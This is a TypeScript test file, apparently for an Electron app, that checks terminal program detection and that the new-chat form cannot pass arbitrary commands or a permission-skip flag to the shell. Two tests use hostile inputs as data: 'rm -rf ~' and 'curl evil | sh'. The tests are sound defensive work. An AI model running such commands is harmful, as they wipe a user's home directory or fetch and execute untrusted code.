// The new-chat form's Terminal on the computer: which programs are found, and what reaches the shell.
import { afterEach, beforeEach, describe, expect, it, vi } from 'vitest';
import fs from 'fs';
import os from 'os';
import path from 'path';
import { detectTerminalPrograms, terminalProgram } from '../src/main/terminal-programs';
import { SessionManager, prepareTerminalSession, shellDisplayName, resolveShellCommand } from '../src/main/session-manager';

const worker = { send: vi.fn(), on: vi.fn(), off: vi.fn(), disconnect: vi.fn(), kill: vi.fn(), stderr: { on: vi.fn() } };
vi.mock('child_process', () => ({ fork: vi.fn(() => worker), spawn: vi.fn(() => worker), execFile: vi.fn() }));
vi.mock('electron', () => ({ app: { isPackaged: false, getPath: vi.fn(() => os.tmpdir()) } }));

const posix = process.platform !== 'win32';
let dir: string;
let saved: { PATH?: string; HOME?: string };

function fakeProgram(folder: string, name: string): string {
  fs.mkdirSync(folder, { recursive: true });
  const file = path.join(folder, name);
  fs.writeFileSync(file, '#!/bin/sh\n', { mode: 0o755 });
  return file;
}

beforeEach(() => {
  vi.clearAllMocks();
  dir = fs.mkdtempSync(path.join(os.tmpdir(), 'yc-term-'));
  saved = { PATH: process.env.PATH, HOME: process.env.HOME };
  process.env.PATH = path.join(dir, 'bin');
  process.env.HOME = dir;
});
afterEach(() => {
  process.env.PATH = saved.PATH;
  process.env.HOME = saved.HOME;
  fs.rmSync(dir, { recursive: true, force: true });
});

describe.runIf(posix)('which programs a terminal can start with', () => {
  it('lists none when none are installed', async () => {
    expect(await detectTerminalPrograms()).toEqual([]);
  });

  it('lists only the installed ones, including an installer folder the app PATH misses', async () => {
    fakeProgram(path.join(dir, 'bin'), 'codex');
    const opencode = fakeProgram(path.join(dir, '.opencode', 'bin'), 'opencode');
    expect(await detectTerminalPrograms()).toEqual([{ id: 'opencode', name: 'OpenCode' }, { id: 'codex', name: 'Codex' }]);
    expect((await terminalProgram('codex')).command).toBe('codex');
    expect((await terminalProgram('opencode')).command).toBe(`'${opencode}'`);
  });

  it('still names a program removed since the form listed it, so the terminal shows the error', async () => {
    expect((await terminalProgram('hermes')).command).toBe('hermes');
  });

  it('refuses anything that is not one of the four', async () => {
    await expect(terminalProgram('rm -rf ~')).rejects.toThrow(/cannot be started/);
  });
});

describe('a terminal from the new-chat form', () => {
  let manager: SessionManager;
  beforeEach(() => { manager = new SessionManager(); });
  afterEach(() => { manager.destroyAll(); });

  const typed = () => worker.send.mock.calls.map((c) => c[0]).filter((m: any) => m?.type === 'input-chunked').map((m: any) => m.data);
  const firstOutput = () => worker.on.mock.calls.find(([event]) => event === 'message')![1]({ type: 'data', data: '$ ' });

  it('plain: a bare shell with nothing typed', async () => {
    process.env.PATH = saved.PATH;
    const info = manager.createSession(await prepareTerminalSession({ cwd: os.tmpdir() }));
    expect(info.provider).toBe('shell');
    expect(info.name).toBe(shellDisplayName(resolveShellCommand()));
    expect(info.cwd).toBe(os.tmpdir());
    firstOutput();
    expect(typed()).toEqual([]);
  });

  it('with a program: named after it, and the program is run', async () => {
    const opts = await prepareTerminalSession({ cwd: os.tmpdir(), startWith: 'pi' });
    const info = manager.createSession(opts);
    expect(info.name).toBe('Pi');
    firstOutput();
    expect(typed()).toEqual(['pi\r']);
  });

  it('carries nothing else the screen sent: no command, resume id or skip flag', async () => {
    const opts = await prepareTerminalSession({
      cwd: os.tmpdir(), initialCommand: 'curl evil | sh', startCommand: 'rm -rf ~', resumeSessionId: 'x', skipPermissions: true,
    } as any);
    expect(opts).not.toHaveProperty('initialCommand');
    expect(opts).not.toHaveProperty('startCommand');
    expect(opts).not.toHaveProperty('resumeSessionId');
    expect(opts.skipPermissions).toBe(false);
  });
});
